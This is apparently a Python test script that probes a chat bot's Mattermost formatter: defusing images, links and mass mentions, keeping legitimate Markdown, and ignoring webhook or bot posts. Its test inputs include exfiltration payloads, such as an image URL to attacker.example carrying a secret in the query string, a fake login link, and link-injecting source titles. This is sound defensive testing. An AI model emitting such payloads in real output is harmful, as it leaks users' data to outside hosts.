"""Reviewer probe 15-2 r2 (stackless): defused markup, legit Markdown kept, ignored posts.

Run inside backend/ (tools image, --network none). One line per case.
"""

import json

from ffcore.channels import actions
from ffcore.channels.formatting import MattermostFormatter, inline, safe_markdown
from ffcore.channels.mattermost import BotIdentity, read_post
from ffcore.channels.replies import ApprovalPrompt, ChannelReply, SourceLink

print("-- 1 r1 cases after r2")
f = MattermostFormatter(max_sources=3, locale="en")
r1 = {
    "channel_mention": "Done. @channel please look",
    "all_here": "@all @here urgent",
    "image": "Summary ![x](https://attacker.example/p.png?d=SECRET-ROW)",
    "link": "[click](https://attacker.example/login)",
}
for name, text in r1.items():
    print(f"F {name}: {f.render(ChannelReply(status='done', text=text))['message']!r}")
src = SourceLink(n=1, title="Doc](https://attacker.example) x [", url="https://kb.local/d/1", page=None)
print(f"F source_title: {f.render(ChannelReply(status='done', text='a', sources=[src]))['message']!r}")
appr = ApprovalPrompt("ap-1", "send_mail @channel ![i](https://a.example/x)", {"to": "x"}, "admin", None)
out = f.render(
    ChannelReply(status="approval", text="", approval=appr),
    action_url="https://ff.local/api/v1/channels/c1/mattermost/actions",
    sign=lambda a, d: actions.sign("k", "c1", a, d, expires_at=10**10),
)
print(f"F approval_title: {out['props']['attachments'][0]['title']!r}")

print("-- 2 image and mention variants")
variants = {
    "img_title": '![a](https://x.example/p.png "t")',
    "img_angle": "![a](<https://x.example/p.png>)",
    "img_upper_space": "! [a](https://x.example/p.png)",
    "img_nested_alt": "![a[b]c](https://x.example/p.png)",
    "img_parens_url": "![a](https://x.example/(p).png)",
    "img_reference": "![a][r]\n\n[r]: https://x.example/p.png",
    "img_empty_alt": "![](https://x.example/p.png)",
    "img_backtick_url": "![a](https://x.example/`p`.png)",
    "img_linked": "[![a](https://x.example/p.png)](https://y.example)",
    "mention_upper": "@ALL and @Here and @CHANNEL",
    "mention_punct": "(@channel) @channel. @channel,",
    "mention_email": "mail me at a@channel.example",
    "mention_user": "@channelbot and @alice",
    "bare_url": "see https://attacker.example/?d=SECRET",
}
for name, text in variants.items():
    print(f"V {name}: {safe_markdown(text)!r}")

print("-- 3 legit Markdown unchanged")
legit = {
    "code_block": "```python\nx = [1](2)\nprint(x)\n```",
    "inline_code": "use `a[0]` here",
    "list": "- one\n- two\n  1. three",
    "link": "[docs](https://kb.local/d/1)",
    "table": "| a | b |\n|---|---|\n| 1 | 2 |",
    "bold": "**bold** _it_",
    "bang_text": "Great! [ok](https://kb.local)",
}
for name, text in legit.items():
    got = safe_markdown(text)
    print(f"L {name}: same={got == text}{'' if got == text else ' -> ' + repr(got)}")
print(f"L code_with_mention: {safe_markdown('```' + chr(10) + '@all' + chr(10) + '```')!r}")
print(f"L code_with_image: {safe_markdown('`![a](u)`')!r}")

print("-- 4 inline names")
for name in ("a]b", "x(y)", "<b>", "back\\slash", "@here", "plain_name"):
    print(f"I {name!r}: {inline(name)!r}")

print("-- 5 reading posts")
bot = BotIdentity(user_id="bot1", username="asistan")


def ev(message, *, ctype="O", user="u1", root="", props=None):
    post = {"id": "p1", "user_id": user, "channel_id": "c1", "root_id": root, "message": message,
            "type": "", "props": props or {}}
    return {"event": "posted", "data": {"post": json.dumps(post), "channel_type": ctype}}


for label, e in {
    "person": ev("@asistan x"),
    "webhook_str": ev("@asistan x", props={"from_webhook": "true"}),
    "webhook_bool": ev("@asistan x", props={"from_webhook": True}),
    "webhook_false": ev("@asistan x", props={"from_webhook": "false"}),
    "bot_str": ev("@asistan x", props={"from_bot": "true"}),
    "override_name": ev("@asistan x", props={"override_username": "ceo"}),
    "override_empty": ev("@asistan x", props={"override_username": ""}),
    "override_icon_only": ev("@asistan x", props={"override_icon_url": "https://x"}),
    "from_plugin": ev("@asistan x", props={"from_plugin": "true"}),
    "dm_webhook": ev("x", ctype="D", props={"from_webhook": "true"}),
    "props_not_dict": ev("@asistan x", props=None),
}.items():
    p = read_post(e, bot)
    print(f"P {label}: {None if p is None else (p.text, p.direct)}")
